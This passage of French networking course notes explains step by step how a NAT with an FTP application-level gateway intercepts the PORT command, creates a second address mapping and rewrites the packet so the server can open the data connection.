
- Le client `FTP` interne (`192.168.2.1:49050`) initie une connexion vers le serveur (`8.8.8.8:21`).
- Le `NAT`/`ALG` crée l'association habituelle :
  `A1 : 192.168.2.1:49050  ↔  198.18.1.254:10001`
- Rien de spécial ici, c'est du `NAPT` classique.

**Étape 2 — Interception de la commande PORT**

- L'utilisateur demande un téléchargement. Le client envoie, dans la connexion de contrôle : `PORT 192.168.2.1,49051`
- C'est là que l'`ALG` intervient : elle lit le contenu applicatif (`ce qu'un NAT classique ne fait jamais`) et reconnaît cette commande `FTP`.

**Étape 3 — Création d'une deuxième association**

- L'`ALG` anticipe que le serveur va vouloir se connecter en retour sur `192.168.2.1:49051` (l'adresse privée annoncée). Elle choisit donc par avance un couple public disponible et crée une nouvelle association :
  `A2 : 192.168.2.1:49051  ↔  198.18.1.254:10002`

**Étape 4 — Réécriture du contenu applicatif**

- L'`ALG` modifie elle-même le contenu du paquet `FTP` avant de l'envoyer : elle remplace `PORT 192.168.2.1,49051` par `PORT 198.18.1.254,10002`.
- Le paquet (avec son contenu modifié) est ensuite traduit normalement via `A1` pour l'en-tête.

**Étape 5 — Le serveur peut maintenant se connecter**

- Le serveur `FTP` reçoit une adresse publique et valide (`198.18.1.254:10002`). Il ouvre la connexion de données vers cette adresse.
- Quand ce paquet arrive au `NAT`, l'association `A2`, préparée à l'étape 3, permet de le retraduire vers `192.168.2.1:49051` et de le livrer au bon client interne.
